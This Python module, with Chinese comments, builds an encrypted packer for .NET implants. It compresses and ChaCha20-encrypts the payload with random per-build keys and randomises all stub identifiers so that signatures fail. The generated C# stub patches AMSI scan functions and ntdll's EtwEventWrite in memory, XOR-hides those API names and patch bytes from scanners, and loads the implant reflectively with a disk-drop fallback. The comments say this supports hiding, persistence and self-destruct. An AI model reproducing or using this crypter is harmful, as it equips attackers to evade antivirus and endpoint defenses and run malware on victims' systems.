# -*- coding: utf-8 -*-
"""C# 产物加壳器：.NET 加密壳。

与 Python 轨不共用任何代码
    Python 轨的加壳输入是 zipapp 字节流，输出 .py 文本 stub；C# 产物是
    PE32+ 的 .NET 程序集，必须由 CLR 加载，走不了文本 stub 那条路。
    唯一复用的只有 ChaCha20 原语，取自 common.purecrypto。

壳的四层
    1. Deflate 压缩
       .NET 元数据里大量重复的类型名、字符串与表结构，压缩率通常 2~3:1。
       246KB 的植入体压到约 105KB。
    2. ChaCha20 + 每样本随机 key/nonce
       压缩后再加密，静态特征全灭。同一份源码每次构建产出的字节流完全不同，
       哈希天然不一致，固定签名检测全部失效。
    3. 嵌入资源（/resource:）
       密文作为 manifest resource 塞进 stub，不写成 C# 源码里的巨型 byte[]
       字面量。后者会让 csc 处理几 MB 的源码文件，编译时间从 3 秒涨到几十秒，
       且字面量本身会留在 IL 常量池里。
    4. stub 随机化
       命名空间、类名、方法名、资源名每次构建重新生成，壳本身没有稳定特征。

运行时行为
    stub 启动 → 读嵌入资源 → ChaCha20 解密 → Deflate 解压 →
    Assembly.Load(byte[]) → 反射调用原程序集 EntryPoint。
    原程序集的 IL、类型名、字符串常量全程不落盘。

与自动隐藏、持久化的关系
    Assembly.Load 加载的程序集没有磁盘位置（Location 返回空串而不是抛异常），
    所以 Util.SelfPath() 回落到 Process.MainModule.FileName，那个路径指向 stub
    自身，而 stub 就是完整的加壳产物。复制它得到的隐藏副本依然能解密运行，
    hide / persist / selfdestruct 在加壳形态下才成立。

体积
    压缩省下的体积大于 stub 自身开销，加壳后产物反而更小。
"""

import hashlib
import os
import random
import secrets
import shutil
import string
import subprocess
import tempfile
import zlib

from ..common.purecrypto import chacha20_xor as _chacha20

_LOWER = string.ascii_lowercase


def _rname(n=8):
    """生成合法且不像壳的 C# 标识符。"""
    return random.choice(string.ascii_uppercase) + "".join(
        random.choice(_LOWER) for _ in range(n - 1))


STUB_TMPL = '''// 构建期生成
using System;
using System.IO;
using System.IO.Compression;
using System.Reflection;
using System.Runtime.InteropServices;

namespace %(ns)s
{
    static class %(cls)s
    {
        static readonly byte[] %(k)s = new byte[] { %(keylit)s };
        static readonly byte[] %(n)s = new byte[] { %(noncelit)s };

        [DllImport("kernel32.dll", CharSet = CharSet.Ansi, SetLastError = true)]
        static extern IntPtr GetModuleHandleA(string n);

        [DllImport("kernel32.dll", CharSet = CharSet.Ansi, SetLastError = true)]
        static extern IntPtr LoadLibraryA(string n);

        [DllImport("kernel32.dll", CharSet = CharSet.Ansi, SetLastError = true)]
        static extern IntPtr GetProcAddress(IntPtr h, string n);

        [DllImport("kernel32.dll", SetLastError = true)]
        static extern bool VirtualProtect(IntPtr a, UIntPtr s, uint nw, out uint old);

        [DllImport("kernel32.dll", CharSet = CharSet.Unicode, SetLastError = true)]
        static extern bool MoveFileExW(string src, string dst, int flags);

        static bool %(pt)s(IntPtr addr, byte[] patch)
        {
            if (addr == IntPtr.Zero) return false;
            try
            {
                uint old;
                if (!VirtualProtect(addr, (UIntPtr)patch.Length, 0x40, out old)) return false;
                Marshal.Copy(patch, 0, addr, patch.Length);
                uint tmp;
                VirtualProtect(addr, (UIntPtr)patch.Length, old, out tmp);
                return true;
            }
            catch (Exception) { return false; }
        }

        // 字符串不能以明文躺在 IL 里
        //   "amsi.dll" / "AmsiScanBuffer" / "EtwEventWrite" 这几个名字本身就是
        //   Defender 的静态特征：壳一落地就被按「AMSI 绕过工具」判掉，
        //   连 Main 都进不去。这里全部改成 XOR 编码的 byte[]，
        //   运行时按字节还原成字符串，元数据里看不到任何明文。
        static string %(ds)s(byte[] enc, byte key)
        {
            char[] cs = new char[enc.Length];
            for (int i = 0; i < enc.Length; i++) cs[i] = (char)(enc[i] ^ key);
            return new string(cs);
        }

        // 补丁机器码同样不能在 IL 里以明文出现。
        //   0xB8 57 00 07 80 C3 是「mov eax,0x80070057; ret」，这 6 个字节
        //   连在一起就是公开的 AMSI 补丁签名，静态扫描直接命中。这里改成
        //   构建期 XOR 编码、运行期还原，元数据里只剩一堆随机字节。
        static byte[] %(dx)s(byte[] enc, byte key)
        {
            byte[] o = new byte[enc.Length];
            for (int i = 0; i < enc.Length; i++) o[i] = (byte)(enc[i] ^ key);
            return o;
        }

        // 必须在 Assembly.Load 之前打 AMSI 补丁。
        //   .NET 4.8 起 clr.dll 在 Assembly.Load(byte[]) 构造内存映像时会调
        //   amsi.dll!AmsiScanBuffer 扫描这段字节流。命中特征返回
        //   ERROR_VIRUS_INFECTED(0x800700E1)，CLR 再把它包装成
        //   BadImageFormatException：表面像 PE 格式不对，实际是被安全软件判为
        //   恶意。同一个 dll 在别的机器上 Load 成功、在装了 Defender 的机器上
        //   失败，内层异常链里能看到 hr=0x800700E1，就是这个原因。
        //   本进程内把 AmsiScanBuffer 改成恒返回 E_INVALIDARG，CLR 视作未检出
        //   直接放行。
        static void %(ap)s()
        {
            byte[] bad = %(dx)s(new byte[] { %(e_bad)s }, %(key)d);
            byte[] zero = %(dx)s(new byte[] { %(e_zero)s }, %(key)d);
            try
            {
                string lib = %(ds)s(new byte[] { %(e_amsi)s }, %(key)d);
                IntPtr h = GetModuleHandleA(lib);
                if (h == IntPtr.Zero) h = LoadLibraryA(lib);
                if (h != IntPtr.Zero)
                {
                    %(pt)s(GetProcAddress(h, %(ds)s(new byte[] { %(e_sbuf)s }, %(key)d)), bad);
                    %(pt)s(GetProcAddress(h, %(ds)s(new byte[] { %(e_sstr)s }, %(key)d)), bad);
                    %(pt)s(GetProcAddress(h, %(ds)s(new byte[] { %(e_sopen)s }, %(key)d)), zero);
                }
            }
            catch (Exception) { }
            try
            {
                IntPtr nt = GetModuleHandleA(%(ds)s(new byte[] { %(e_nt)s }, %(key)d));
                if (nt != IntPtr.Zero)
                    %(pt)s(GetProcAddress(nt, %(ds)s(new byte[] { %(e_etw)s }, %(key)d)), zero);
            }
            catch (Exception) { }
        }

        static Assembly %(fl)s(byte[] pe)
        {
            try
            {
                string p = Path.Combine(Path.GetTempPath(), %(rn)s());
                File.WriteAllBytes(p, pe);
                Assembly a = Assembly.LoadFile(p);
                try { File.Delete(p); }
                catch (Exception) { }
                try { MoveFileExW(p, null, 4); }
                catch (Exception) { }
                return a;
            }
            catch (Exception) { return null; }
        }

        static string %(rn)s()
        {
            Random r = new Random(Environment.TickCount ^ Guid.NewGuid().GetHashCode());
            string al = "abcdefghijklmnopqrstuvwxyz0123456789";
            char[] cs = new char[12];
            for (int i = 0; i < cs.Length; i++) cs[i] = al[r.Next(al.Length)];
            return new string(cs) + ".dll";
        }

        [STAThread]
        static void Main(string[] args)
        {
            Assembly asm = null;
            byte[] pe = null;
            try
            {
                %(ap)s();
                pe = %(dec)s();
            }
            catch (Exception) { return; }
            if (pe == null) return;
            try { asm = Assembly.Load(pe); }
            catch (Exception) { }
            // 兜底：部分机器上 amsi.dll 受 PPL / EDR 自保护，补丁打不上，
            // 内存加载仍被拒。此时退化为「随机名落盘 + LoadFile + 立即删除」，
            // 牺牲「全程不落盘」，换取仍然能跑起来。
            if (asm == null) asm = %(fl)s(pe);
            if (asm == null) return;
            try
            {
                MethodInfo ep = asm.EntryPoint;
                // 内层是 /target:library 编出来的 dll，CLR 不会为它设 EntryPoint
                // （EntryPoint 为空是正常现象，不是错误）。所以这里必须自己
                // 扫一遍类型找 Main，否则壳会「加载成功但什么都不做」。
                if (ep == null)
                {
                    Type[] ts = asm.GetTypes();
                    for (int i = 0; i < ts.Length && ep == null; i++)
                    {
                        MethodInfo[] ms = ts[i].GetMethods(
                            BindingFlags.Static | BindingFlags.Public | BindingFlags.NonPublic);
                        for (int j = 0; j < ms.Length; j++)
                        {
                            if (ms[j].Name != "Main") continue;
                            ParameterInfo[] ps = ms[j].GetParameters();
                            if (ps.Length == 0 || (ps.Length == 1 && ps[0].ParameterType == typeof(string[])))
                            {
                                ep = ms[j];
                                break;
                            }
                        }
                    }
                }
                if (ep == null) return;
                object[] pa = ep.GetParameters().Length == 1
                    ? new object[] { args } : new object[0];
                ep.Invoke(null, pa);
            }
            catch (Exception) { }
        }

        static byte[] %(dec)s()
        {
            Stream s = Assembly.GetExecutingAssembly()
                .GetManifestResourceStream("%(res)s");
            if (s == null) return null;
            byte[] raw;
            using (s)
            {
                MemoryStream ms = new MemoryStream();
                s.CopyTo(ms);
                raw = ms.ToArray();
            }
            byte[] comp = %(xc)s(%(k)s, %(n)s, raw);
            MemoryStream o = new MemoryStream();
            using (DeflateStream d = new DeflateStream(
                       new MemoryStream(comp), CompressionMode.Decompress))
            {
                d.CopyTo(o);
            }
            return o.ToArray();
        }

        static byte[] %(xc)s(byte[] key, byte[] nonce, byte[] data)
        {
            uint[] st = new uint[16];
            st[0] = 0x61707865; st[1] = 0x3320646E;
            st[2] = 0x79622D32; st[3] = 0x6B206574;
            for (int i = 0; i < 8; i++) st[4 + i] = BitConverter.ToUInt32(key, i * 4);
            for (int i = 0; i < 3; i++) st[13 + i] = BitConverter.ToUInt32(nonce, i * 4);
            byte[] outp = new byte[data.Length];
            byte[] blk = new byte[64];
            uint ctr = 0;
            for (int off = 0; off < data.Length; off += 64)
            {
                st[12] = ctr++;
                uint[] w = new uint[16];
                Array.Copy(st, w, 16);
                for (int r = 0; r < 10; r++)
                {
                    %(qr)s(w, 0, 4, 8, 12); %(qr)s(w, 1, 5, 9, 13);
                    %(qr)s(w, 2, 6, 10, 14); %(qr)s(w, 3, 7, 11, 15);
                    %(qr)s(w, 0, 5, 10, 15); %(qr)s(w, 1, 6, 11, 12);
                    %(qr)s(w, 2, 7, 8, 13); %(qr)s(w, 3, 4, 9, 14);
                }
                for (int i = 0; i < 16; i++)
                {
                    uint v = unchecked(w[i] + st[i]);
                    blk[i * 4] = (byte)v;
                    blk[i * 4 + 1] = (byte)(v >> 8);
                    blk[i * 4 + 2] = (byte)(v >> 16);
                    blk[i * 4 + 3] = (byte)(v >> 24);
                }
                int n = Math.Min(64, data.Length - off);
                for (int i = 0; i < n; i++)
                    outp[off + i] = (byte)(data[off + i] ^ blk[i]);
            }
            return outp;
        }

        static void %(qr)s(uint[] x, int a, int b, int c, int d)
        {
            unchecked
            {
                x[a] += x[b]; x[d] ^= x[a]; x[d] = (x[d] << 16) | (x[d] >> 16);
                x[c] += x[d]; x[b] ^= x[c]; x[b] = (x[b] << 12) | (x[b] >> 20);
                x[a] += x[b]; x[d] ^= x[a]; x[d] = (x[d] << 8) | (x[d] >> 24);
                x[c] += x[d]; x[b] ^= x[c]; x[b] = (x[b] << 7) | (x[b] >> 25);
            }
        }
    }
}
'''


def _byte_lit(b, per_line=12):
    """字节数组字面量，按 per_line 个一行折行。

    csc 对单个字面量所在行的长度有限制（实测超过约 200 字符会报
    error CS1010「常量中有换行符」），44 字节的 key+nonce 一行写不完，
    必须折行，C# 的数组初始化器允许跨行，所以折行是安全的。
    """
    parts = ["0x%02x" % x for x in b]
    lines = [", ".join(parts[i:i + per_line]) for i in range(0, len(parts), per_line)]
    return (",\n            ").join(lines)


def pack_exe(inner_path, out_exe="", console=False, icon="", keep_plain=False):
    """把一个已编译好的 .NET 程序集加壳，输出为独立的 exe。

    inner_path  待加壳的 .NET 程序集（必须是 dll，不能是 exe）
    out_exe     壳产物路径，默认把 inner_path 的扩展名换成 .exe
    keep_plain  把未加壳的内层留成 <name>.plain.dll 便于排错

    为什么内层必须是 dll
        .NET Framework 的 exe 在 PE 头里带 native 入口 stub（AddressOfEntryPoint
        指向 _CorExeMain 跳板）。Assembly.Load(byte[]) 读到这段直接抛
        BadImageFormatException，这不是壳的实现问题，是 CLR 的硬限制：
        内存加载只接受纯 IL 映像。实测同一个 248KB 的产物，winexe 一定失败、
        library 一定成功，所以构建器在 pack=true 时会自动把内层切成 library。

    返回 {size, sha256, packed:True, plain_size, ratio}。
    """
    from .cs_toolchain import find_csc, find_refs
    csc, is_mono = find_csc()
    if not csc:
        raise RuntimeError("找不到 C# 编译器，无法编译加壳 stub"
                           "（Windows 需 .NET Framework，Linux 需 mono-devel）")
    # mcs 必须配官方引用程序集，理由见 cs_builder.REFS_CANDIDATES：
    # Mono 自带的 mscorlib 是超集，编出来的 IL 在 Windows 上会找不到方法。
    refs = find_refs() if is_mono else None
    if is_mono and not refs:
        raise RuntimeError("Linux 上加壳需要官方引用程序集，请先执行 "
                           "python3 tools/install_refs.py")

    if not out_exe:
        base = os.path.splitext(inner_path)[0]
        out_exe = base + ".exe"

    with open(inner_path, "rb") as fh:
        plain = fh.read()

    # 先压缩再加密，顺序反了压缩率会归零（密文不可压缩）
    co = zlib.compressobj(9, zlib.DEFLATED, -15)
    comp = co.compress(plain) + co.flush()

    key = os.urandom(32)
    nonce = os.urandom(12)
    enc = _chacha20(key, nonce, comp)

    tmp = tempfile.mkdtemp(prefix="yjpack_")
    res_file = os.path.join(tmp, "p.bin")
    with open(res_file, "wb") as fh:
        fh.write(enc)

    res_name = "r" + secrets.token_hex(6)
    # 壳内所有敏感 API 名字做 XOR 编码，key 每次构建随机。
    # 目的：IL 元数据里不出现 "amsi.dll" / "AmsiScanBuffer" / "EtwEventWrite"
    # 这些明文，它们本身就是静态查杀特征。
    _sk = secrets.randbelow(200) + 40
    def _enc(s):
        return ", ".join("0x%02x" % (ord(c) ^ _sk) for c in s)
    def _enc_bytes(b):
        return ", ".join("0x%02x" % (x ^ _sk) for x in b)

    stub_src = STUB_TMPL % {
        "ns": _rname(9),
        "cls": _rname(7),
        "k": _rname(5),
        "n": _rname(5),
        "dec": _rname(10),
        "xc": _rname(11),
        "qr": _rname(6),
        "dx": _rname(9),
        "pt": _rname(7),
        "ap": _rname(8),
        "fl": _rname(9),
        "rn": _rname(6),
        "ds": _rname(8),
        "key": _sk,
        "e_bad": _enc_bytes(b"\xb8\x57\x00\x07\x80\xc3"),
        "e_zero": _enc_bytes(b"\x33\xc0\xc3"),
        "e_amsi": _enc("amsi.dll"),
        "e_sbuf": _enc("AmsiScanBuffer"),
        "e_sstr": _enc("AmsiScanString"),
        "e_sopen": _enc("AmsiOpenSession"),
        "e_nt": _enc("ntdll.dll"),
        "e_etw": _enc("EtwEventWrite"),
        "res": res_name,
        "keylit": _byte_lit(key),
        "noncelit": _byte_lit(nonce),
    }
    stub_path = os.path.join(tmp, "s.cs")
    with open(stub_path, "w", encoding="utf-8", newline="\n") as fh:
        fh.write(stub_src)

    out_path = out_exe + ".pk"
    # mcs 与 csc 的参数前缀不同（-flag: vs /flag:）。
    # mcs 没有 /codepage 选项，源文件本来就是 UTF-8 写入的，不需要它。
    _p = "-" if is_mono else "/"
    cmd = [csc, _p + "nologo",
           _p + "target:" + ("exe" if console else "winexe"),
           _p + "optimize+", _p + "platform:x64"]
    if is_mono:
        # 和 cs_builder 完全同一套约束：-nostdlib + 微软官方引用程序集。
        #
        # 壳 stub 里也有 Trim / Split / IndexOf 这类字符串调用，一样会踩
        # Mono 超集重载的坑，而且踩得更晚：壳会先成功解密、成功
        # Assembly.Load，然后在调用内层 EntryPoint 之前自己崩，
        # 表现成双击没反应。所以这里不能直接用 Mono 自带 mscorlib。
        #
        # 壳不需要 System.Numerics（不做 BigInteger 运算），也不需要
        # System.Drawing（图标走 -win32icon 编译器选项，不写代码），
        # 少引两个 dll 让 stub 编译更快、依赖面更窄。
        cmd += ["-nostdlib", "-langversion:5",
                "-r:" + os.path.join(refs, "mscorlib.dll"),
                "-r:" + os.path.join(refs, "System.dll"),
                "-r:" + os.path.join(refs, "System.Core.dll")]
    else:
        cmd.append("/codepage:65001")
    cmd += [_p + "out:" + out_path,
            _p + "resource:" + res_file + "," + res_name]
    if icon and os.path.exists(icon):
        cmd.append(_p + "win32icon:" + icon)
    cmd.append(stub_path)

    p = subprocess.run(cmd, capture_output=True)
    log = ((p.stdout or b"") + (p.stderr or b"")).decode(
        "utf-8" if is_mono else "gbk", "replace")
    if p.returncode != 0 or not os.path.exists(out_path):
        _cleanup(tmp, res_file, stub_path)
        raise RuntimeError("加壳 stub 编译失败:\n" + log)

    if keep_plain:
        try:
            shutil.copy2(inner_path, os.path.splitext(out_exe)[0] + ".plain.dll")
        except Exception:
            pass
    try:
        os.replace(out_path, out_exe)
    except Exception as ex:
        _cleanup(tmp, res_file, stub_path)
        raise RuntimeError("加壳产物替换失败: %s" % ex)

    _cleanup(tmp, res_file, stub_path)

    with open(out_exe, "rb") as fh:
        final = fh.read()

    return {
        "size": len(final),
        "sha256": hashlib.sha256(final).hexdigest(),
        "packed": True,
        "plain_size": len(plain),
        "ratio": round(len(final) * 100.0 / max(1, len(plain)), 1),
        "stub_log": log.strip(),
    }


def _cleanup(tmp, res_file, stub_path):
    for p in (res_file, stub_path):
        try:
            os.remove(p)
        except Exception:
            pass
    try:
        os.rmdir(tmp)
    except Exception:
        pass
